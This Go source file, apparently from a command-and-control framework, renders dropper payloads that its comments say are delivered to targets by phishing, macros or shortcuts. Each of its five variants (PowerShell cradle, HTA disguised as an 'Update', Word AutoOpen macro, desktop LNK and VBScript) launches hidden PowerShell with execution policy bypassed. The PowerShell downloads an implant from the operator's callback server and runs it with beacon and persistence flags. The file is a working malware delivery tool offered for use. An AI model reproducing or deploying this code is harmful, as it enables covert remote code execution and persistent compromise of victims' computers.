package shellpayload

import (
	"fmt"
	"strings"
)

// Droppers: tiny text launchers an operator hands to a target (phishing,
// macro, shortcut) that fetch the real implant from the panel's callback base
// and start it hidden. Each one carries the beacon id and callback URL so the
// operator can correlate the hit with the C2 Manager row.

// DropperTypes lists the supported dropper kinds.
func DropperTypes() []string {
	return []string{"cradle", "hta", "macro", "lnk", "vbsrun"}
}

// RenderDropper returns the launcher text for the kind. exeURL is the full URL
// the launcher downloads the implant from; when empty it is derived as
// <callback>/files/<id>.exe.
func RenderDropper(kind, callback, id, exeURL string) (string, error) {
	cb := strings.TrimRight(strings.TrimSpace(callback), "/")
	if id == "" {
		id = NewID()
	}
	if exeURL == "" {
		exeURL = cb + "/files/" + id + ".exe"
	}
	switch strings.ToLower(strings.TrimSpace(kind)) {
	case "cradle":
		return fmt.Sprintf(`powershell.exe -NoProfile -ExecutionPolicy Bypass -WindowStyle Hidden -Command "$p='%s'; $d=Join-Path $env:APPDATA 'artex_implant_%s.exe'; (New-Object Net.WebClient).DownloadFile($p,$d); Start-Process $d -ArgumentList '-beacon','-persist' -WindowStyle Hidden"
`, exeURL, id), nil
	case "hta":
		return fmt.Sprintf(`<html><head><title>Update</title>
<HTA:APPLICATION ID="artex" APPLICATIONNAME="Update" WINDOWSTATE="minimize" SHOWINTASKBAR="yes"/>
<script language="VBScript">
Set sh = CreateObject("WScript.Shell")
sh.Run "powershell.exe -NoProfile -ExecutionPolicy Bypass -WindowStyle Hidden -Command ""$p='%s'; $d=Join-Path $env:APPDATA 'artex_implant_%s.exe'; (New-Object Net.WebClient).DownloadFile($p,$d); Start-Process $d -ArgumentList '-beacon','-persist' -WindowStyle Hidden""", 0, False
window.close
</script></head><body></body></html>
`, exeURL, id), nil
	case "macro":
		return fmt.Sprintf(`Sub AutoOpen()
  Dim c As String
  c = "powershell.exe -NoProfile -ExecutionPolicy Bypass -WindowStyle Hidden -Command ""$p='%s'; $d=Join-Path $env:APPDATA 'artex_implant_%s.exe'; (New-Object Net.WebClient).DownloadFile($p,$d); Start-Process $d -ArgumentList '-beacon','-persist' -WindowStyle Hidden"""
  Shell c, vbHide
End Sub
`, exeURL, id), nil
	case "lnk":
		return fmt.Sprintf(`' Creates %s.lnk on the user's Desktop pointing at the hidden PowerShell cradle.
Set sh = CreateObject("WScript.Shell")
Set lnk = sh.CreateShortcut(sh.SpecialFolders("Desktop") & "\artex_%s.lnk")
lnk.TargetPath = "powershell.exe"
lnk.Arguments = "-NoProfile -ExecutionPolicy Bypass -WindowStyle Hidden -Command ""$p='%s'; $d=Join-Path $env:APPDATA 'artex_implant_%s.exe'; (New-Object Net.WebClient).DownloadFile($p,$d); Start-Process $d -ArgumentList '-beacon','-persist' -WindowStyle Hidden"""
lnk.WindowStyle = 7
lnk.Save
`, id, id, exeURL, id), nil
	case "vbsrun":
		return fmt.Sprintf(`' artex dropper (VBScript) — fetches %s and starts it hidden
Set sh = CreateObject("WScript.Shell")
sh.Run "powershell.exe -NoProfile -ExecutionPolicy Bypass -WindowStyle Hidden -Command ""$p='%s'; $d=Join-Path $env:APPDATA 'artex_implant_%s.exe'; (New-Object Net.WebClient).DownloadFile($p,$d); Start-Process $d -ArgumentList '-beacon','-persist' -WindowStyle Hidden""", 0, False
`, exeURL, exeURL, id), nil
	}
	return "", fmt.Errorf("unsupported dropper kind %q (supported: %s)", kind, strings.Join(DropperTypes(), ", "))
}
